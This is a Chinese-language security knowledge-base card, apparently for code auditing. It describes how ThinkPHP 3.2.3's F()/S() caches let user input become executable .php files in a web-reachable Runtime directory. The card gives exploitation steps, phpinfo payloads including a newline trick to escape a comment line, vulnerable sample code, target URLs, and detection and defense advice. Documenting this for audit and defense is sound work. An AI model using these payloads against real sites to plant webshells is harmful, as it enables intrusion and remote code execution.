---
id: web-php-framework-thinkphp32-fs-cache-php-webshell
title: ThinkPHP 3.2.3 F()/S() 缓存内容写入 PHP 文件：runtime 可 Web 访问时直接成为 webshell
type: scenario
domain: web
path: web/php/framework
technique: thinkphp32-fs-cache-php-file-webshell
tags:
- php
- thinkphp
- thinkphp3
- cache
- webshell
- file-write
- rce
- code-audit
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V930
  verified_at: '2026-11-17T22:14:29+08:00'
  notes: 已对照原文与图41-47核对：F('key123','<?php phpinfo();?>') 生成 Runtime/Data/key123.php 且访问执行 phpinfo（图42，原文未展示 F 缓存文件内容，卡片已注明实现相关）；S('key',I('input')) 需 %0A 换行跳出 // 注释，图44 md5(key) 文件名、图46 s:13 换行内容、图47 Temp 文件执行 phpinfo 均一致；与 TP5.0 File::set CRLF 卡版本/API/成因不同，非同链；未复跑
url: /docs/web/php/framework/web-php-framework-thinkphp32-fs-cache-php-webshell/
draft: false
kb_aliases:
- ThinkPHP 缓存写马
- TP3 F 缓存漏洞
- TP3 S 缓存漏洞
- Runtime 目录 webshell
- S() 换行注释逃逸
- 缓存文件 include 执行
---

## 一句话结论

ThinkPHP 3.2.3 的 `F()`/`S()` 文件缓存把缓存值以 `.php` 文件写进 `Application/Runtime/Data`、`Application/Runtime/Temp` 等目录；若业务把用户输入作为缓存值（`F('key123', $_GET['x'])`、`S('key', I('input'))`）且 Runtime 目录在 Web 根下可访问，攻击者可写入 PHP 代码并直接请求缓存文件执行，得到 webshell。S 缓存还需用换行符把序列化数据从 `//` 注释行中“顶出来”才能执行。

## 原理

- **F 快速文件缓存**：`F($name, $value)` 把值写入 `DATA_PATH . $name . '.php'`（默认 `Application/Runtime/Data/`）。文件名来自键名、内容来自值；原文用 `F('key123','<?php phpinfo();?>')` 生成 `Runtime/Data/key123.php`，浏览器访问该文件即执行 phpinfo。写入模板随版本实现不同，值中的 PHP 片段可闭合/打断外层代码后执行（原文未展示该文件内容，实测以访问结果为准）。
- **S 缓存**：`S($name, $value)` 经 File 驱动写入 `TEMP_PATH . md5($name) . '.php'`（默认 `Application/Runtime/Temp/`），内容形如：
  ```php
  <?php
  //000000000000s:13:"
  phpinfo();//";
  ?>
  ```
  序列化数据先处于 `//` 单行注释中，普通的 `<?php phpinfo();?>` 值会被注释掉；若值以换行开头（如 `\nphpinfo();//`），序列化字符串 `s:N:"<换行>phpinfo();//"` 中的换行让 `phpinfo();//` 落到下一行、跳出注释成为可执行语句，结尾 `";` 被 `//` 注释，访问缓存文件即执行。
- 两个场景成立的核心条件是 **Runtime 目录位于 Web 可访问路径**：ThinkPHP 应用通常整体部署在站点根下，`Application/Runtime/Data|Temp/*.php` 可直接通过 URL 请求；文件扩展名固定为 `.php`，服务器按 PHP 解析。
- 这是“业务把请求参数当缓存值”造成的审计 sink，不是框架自身的远程漏洞；缓存键名可控时还可控制文件名。

## 触发条件

- ThinkPHP 3.x（原文复现 3.2.3）业务代码用 `F()`/`S()` 缓存用户可控内容，且缓存值未过滤。
- `Application/Runtime/Data`、`Application/Runtime/Temp` 等目录可从 Web 访问（默认部署在站点根目录下）。
- Web 服务器对缓存文件按 PHP 解析（扩展名 `.php`）。

## 利用步骤

1. 代码审计搜索 `F(`、`S(` 调用，确认第二个参数（缓存值）或整段参数来自 `I()`/`$_GET`。
2. 计算/获得缓存文件 URL：F 为 `Application/Runtime/Data/<键名>.php`；S 为 `Application/Runtime/Temp/<md5(键名)>.php`（可用 `?name=key` 自行 md5）。
3. 写入 payload：
   - F：`x=<?php phpinfo();?>`
   - S：`input=%0Aphpinfo();//`（换行开头 + 语句 + `//` 注释尾部）
4. 直接请求缓存文件 URL，PHP 代码执行；换成 webshell 或命令执行语句。

## PoC

```php
// 漏洞写法示例
public function index(){
    F('key123','<?php phpinfo();?>');          // Runtime/Data/key123.php
}
public function index2(){
    S('key', I('input'));                      // Runtime/Temp/md5('key').php
}
```

```text
http://target/Application/Runtime/Data/key123.php
http://target/Application/Runtime/Temp/3c6e0b8a9c15224a8228b9a98ca1531d.php
（S 写入时 input = %0Aphpinfo();//）
```

原文实测 Access 两个缓存文件均执行 phpinfo（PHP 7.0.12），证明 Web 可直接访问并执行。

## 变体与关联

- 模板缓存/选项覆盖导致的缓存文件 include RCE：[[web-php-framework-thinkphp32-cache-option-template-cache-include-rce]]；TP5 的 set 缓存换行注入见 [[web-php-framework-thinkphp50-cache-set-crlf-php-file-injection]]。
- 模板 `<php>` 标签 eval：[[web-php-framework-thinkphp32-php-tag-eval-template-rce]]。
- 边界：Runtime 目录被 Web 服务器拒绝访问、站点根不在应用目录、缓存值经 json/序列化封装且无法跳出注释、或键名不可控导致文件名不可知时，需另找路径（如包含/日志）。

## 检测与防御

- 审计：禁止把请求参数作为缓存值；缓存数据只存结构化、非代码内容。
- 部署：禁止 Web 访问 `Application/Runtime`（Nginx/Apache 规则拒绝），或把 Runtime 移到站点根外；缓存文件写权限限制。
- 检测：Runtime 目录新出现内容异常的 `.php` 缓存文件（含 `eval`/`system`/`phpinfo` 字样）；Web 日志出现对 `Application/Runtime/Data|Temp/*.php` 的直接请求；F/S 键名与值来自参数的访问特征。
